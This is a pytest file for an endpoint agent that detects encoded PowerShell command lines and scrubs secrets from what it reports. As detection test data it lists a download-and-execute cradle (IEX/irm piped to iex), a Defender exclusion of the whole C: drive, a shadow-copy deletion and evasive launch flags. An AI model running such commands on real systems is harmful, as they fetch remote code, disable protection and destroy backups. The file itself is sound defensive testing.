"""Hidden PowerShell commands: noticed while they run, and no part of them kept."""

import base64
import json
import os
import subprocess
import sys
import warnings

import psutil
import pytest
from sentinel_core.events import gather
from sentinel_core.rules import Lists

from sentinel_agent import inventory, shells

SECRET = "hunter2-geheim"
POWERSHELL = r"System32\WindowsPowerShell\v1.0\powershell.exe"


def b64(command):
    return base64.b64encode(command.encode("utf-16-le")).decode()


VALUE = b64("Get-Date")


@pytest.mark.parametrize(
    "arguments,hidden",
    [
        (["-EncodedCommand", VALUE], True),
        (["-NoP", "-ep", "bypass", "-w", "hidden", "-e", VALUE], True),
        (["/ec", VALUE], True),
        (["\u2013ENC", VALUE], True),
        (["-NoProfile", "-Command", "Get-Date"], False),
        # These belong to a script, not to PowerShell.
        (["-File", "build.ps1", "-e", VALUE], False),
        (["-c", "tool", "-enc", VALUE], False),
        (["-ExecutionPolicy", "Bypass"], False),
        (["-enc"], False),
        ([], False),
    ],
)
def test_reads_parameters_as_powershell_does(arguments, hidden):
    assert (shells.encoded(arguments) == VALUE) == hidden


# In parts, so that no antivirus takes this file for the real thing.
@pytest.mark.parametrize(
    "command,harmful",
    [
        ("I`EX (New-Object Net.Web" + "Client).('Down'+'loadString')('https://example.com')", True),
        ("irm https://example.com/a.ps1 | " + "iex", True),
        ("Add-Mp" + "Preference -ExclusionPath C:\\", True),
        ("vssadmin delete " + "shadows /all", True),
        ("Get-CimInstance Win32_Process | ConvertTo-Json", False),
        ("Invoke-WebRequest https://example.com/health -UseBasicParsing", False),
        ("Start-Process notepad.exe", False),
        ("[Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms')", False),
        ("Get-MpPreference; $index = 1", False),
    ],
)
def test_what_is_typical_of_malware(command, harmful):
    assert bool(shells.signs(command)) == harmful


def found(command="Get-Date", by="tool.exe", path=r"C:\Program Files\Tool\tool.exe"):
    value = b64(command)
    item = {
        "key": "1:1", "name": "powershell.exe", "pid": 1, "user": "sam",
        "path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "encoded": {
            "signs": shells.signs(command), "by": by, "by_path": path, "digest": value[-16:],
            "drill": False,
        },
    }  # fmt: skip
    [(key, entry)] = gather("processes", Lists([item], [])).items()
    assert entry.rule == "process.encoded_command"
    return key, entry.finding.level


def test_an_expected_program_hides_nothing_harmful():
    ordinary, level = found()
    assert level == "unusual" and found("Get-Process") == (ordinary, "unusual")
    assert found(path=r"C:\Other\tool.exe")[0] != ordinary
    harmful, level = found("irm https://example.com | " + "iex")
    assert level == "suspicious" and harmful != ordinary
    assert found(by="WINWORD.EXE")[1] == "suspicious"
    assert found(by=None, path=None)[1] == "unusual"


@pytest.fixture
def running():
    """A real process with such a command line. Off Windows, a stand-in that only waits."""
    command = f"$password = '{SECRET}'; Start-Sleep 60"
    if sys.platform == "win32":
        program = [os.path.join(os.environ["SystemRoot"], POWERSHELL), "-NoProfile"]
    else:
        program = [sys.executable, "-c", "import time; time.sleep(60)"]
    p = subprocess.Popen(
        [*program, "-EncodedCommand", b64(command)],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )  # fmt: skip
    yield p
    p.kill()
    p.wait()


def test_nothing_of_a_real_command_is_kept(running, monkeypatch):
    if sys.platform != "win32":
        # The stand-in is Python, whose own -c would end the search.
        monkeypatch.setattr(shells, "_POWERSHELL", {psutil.Process(running.pid).name().lower()})
        real = shells.encoded
        monkeypatch.setattr(shells, "encoded", lambda a: real(a[2:]))
    items = inventory.report("processes")["items"]
    [mine] = [i for i in shells.mark(items) if i["pid"] == running.pid]
    assert mine["encoded"]["by_path"] and mine["encoded"]["signs"] == []
    assert "encoded" not in next(i for i in items if i["pid"] == running.pid), "sent as it was"
    [entry] = gather("processes", Lists([mine], [])).values()
    kept = json.dumps([mine, entry.finding.facts, entry.finding.title], default=str)
    assert SECRET not in kept and b64(SECRET)[:12] not in kept
    # The number of a program that ended can go to another one.
    other = {k: v for k, v in mine.items() if k != "encoded"} | {"key": f"{running.pid}:1"}
    assert shells.mark([other]) == [other]


@pytest.mark.skipif(sys.platform != "win32", reason="Windows only")
def test_ordinary_powershell_on_this_computer():
    """Whatever runs on this computer right now, to see false alarms."""
    items = shells.mark(inventory.report("processes")["items"])
    shown = [i for i in items if i["name"].lower() in shells._POWERSHELL]
    told = [i["encoded"]["by_path"] for i in shown if i.get("encoded")]
    warnings.warn(f"{len(items)} running, {len(shown)} PowerShell, flagged: {told}", stacklevel=1)
    assert not [i for i in shown if i.get("encoded", {}).get("signs")]
